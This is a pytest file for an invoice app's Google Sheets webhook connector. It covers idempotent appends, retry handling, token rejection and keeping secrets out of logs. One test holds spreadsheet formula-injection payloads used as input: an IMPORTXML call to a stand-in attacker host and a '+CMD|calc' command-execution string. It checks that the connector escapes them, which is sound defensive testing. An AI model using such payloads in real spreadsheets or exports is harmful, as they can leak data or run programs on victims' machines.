"""Tests for Google Sheets connector in app/connectors/sheets.py."""

from __future__ import annotations

import json
import uuid
from datetime import date
from decimal import Decimal

import httpx
from sqlalchemy import select

from app.connectors.sheets import build_sheet_row, send_to_sheets, verify_sheets_webhook
from app.db.models import Company, CompanyConnector, ConnectorLog, Document, Record
from app.db.session import SessionLocal


def _seed_sheets_record(
    *,
    status: str = "approved",
    vendor: str = "Zenith Logistics",
    enable_sheets: bool = True,
    webhook_url: str = "https://script.google.com/macros/s/DEMO/exec",
    shared_token: str = "super-secret-token",
) -> uuid.UUID:
    with SessionLocal() as db:
        comp = Company(name=f"SheetsTest-{uuid.uuid4().hex[:8]}")
        db.add(comp)
        db.flush()

        if enable_sheets:
            db.add(
                CompanyConnector(
                    company_id=comp.id,
                    connector_type="sheets",
                    enabled=True,
                    config={"webhook_url": webhook_url, "shared_token": shared_token},
                )
            )

        doc = Document(
            company_id=comp.id,
            sha256_hash=uuid.uuid4().hex + uuid.uuid4().hex,
            filename="zenith.pdf",
            file_type="pdf",
            mime_type="application/pdf",
            size_bytes=800,
            storage_path=f"/tmp/{uuid.uuid4().hex}.pdf",
            uploaded_by="ops@example.com",
        )
        db.add(doc)
        db.flush()

        rec = Record(
            document_id=doc.id,
            company_id=comp.id,
            vendor=vendor,
            invoice_number="INV-2040",
            invoice_date=date(2026, 11, 20),
            currency="USD",
            subtotal=Decimal("200.00"),
            tax=Decimal("15.00"),
            total=Decimal("215.00"),
            status=status,
        )
        db.add(rec)
        db.commit()
        return rec.id


def test_sheets_neutralizes_formula_injection():
    row = build_sheet_row(
        {
            "record_id": "rec-1",
            "vendor": "=IMPORTXML(\"http://evil.example\",\"//a\")",
            "invoice_number": "+CMD|calc",
            "invoice_date": "2026-11-20",
            "currency": "USD",
            "subtotal": "10.00",
            "tax": "0.00",
            "total": "10.00",
            "status": "approved",
            "filename": "@bad.pdf",
        }
    )
    assert row["vendor"].startswith("'=")
    assert row["invoice_number"].startswith("'+")
    assert row["filename"].startswith("'@")


def test_sheets_appends_once_and_hides_secrets_in_logs():
    rec_id = _seed_sheets_record(status="auto_approved")
    sent_bodies: list[dict] = []

    def _handler(request: httpx.Request) -> httpx.Response:
        sent_bodies.append(json.loads(request.content.decode("utf-8")))
        return httpx.Response(200, json={"ok": True, "row_number": 42})

    transport = httpx.MockTransport(_handler)

    with SessionLocal() as db:
        rec = db.get(Record, rec_id)
        res1 = send_to_sheets(
            db,
            rec,
            fast_retry_for_tests=True,
            transport=transport,
        )
        assert res1.ok is True
        assert res1.status == "success"
        assert sent_bodies[0]["token"] == "super-secret-token"
        assert sent_bodies[0]["row"]["vendor"] == "Zenith Logistics"

        # Second call is idempotent
        res2 = send_to_sheets(
            db,
            rec,
            fast_retry_for_tests=True,
            transport=transport,
        )
        assert res2.status == "skipped"
        assert len(sent_bodies) == 1

        log_row = db.scalar(select(ConnectorLog).where(ConnectorLog.record_id == rec_id))
        serialized = json.dumps(log_row.request_payload or {})
        assert "super-secret-token" not in serialized
        assert "script.google.com" not in serialized


def test_sheets_retries_429_and_rejects_bad_token_without_retry():
    rec_id = _seed_sheets_record(status="approved")
    calls = 0

    def _rate_limited_then_ok(_req: httpx.Request) -> httpx.Response:
        nonlocal calls
        calls += 1
        if calls == 1:
            return httpx.Response(429, text="rate limit")
        return httpx.Response(200, json={"ok": True, "row": 2})

    with SessionLocal() as db:
        rec = db.get(Record, rec_id)
        res = send_to_sheets(
            db,
            rec,
            fast_retry_for_tests=True,
            transport=httpx.MockTransport(_rate_limited_then_ok),
        )
        assert res.ok is True
        assert res.attempts == 2

    # Permanent rejection from Apps Script JSON {"ok": False} does not retry
    rec_id_2 = _seed_sheets_record(status="approved")
    bad_calls = 0

    def _bad_token(_req: httpx.Request) -> httpx.Response:
        nonlocal bad_calls
        bad_calls += 1
        return httpx.Response(200, json={"ok": False, "error": "Invalid token"})

    with SessionLocal() as db:
        rec2 = db.get(Record, rec_id_2)
        res2 = send_to_sheets(
            db,
            rec2,
            fast_retry_for_tests=True,
            transport=httpx.MockTransport(_bad_token),
        )
        assert res2.ok is False
        assert bad_calls == 1
        assert "Invalid token" in (res2.error_message or "")


def test_sheets_verify_helper():
    transport = httpx.MockTransport(
        lambda _req: httpx.Response(200, json={"ok": True, "pong": True})
    )
    res = verify_sheets_webhook(
        "https://script.google.com/macros/s/DEMO/exec",
        "my-token",
        transport=transport,
    )
    assert res["ok"] is True
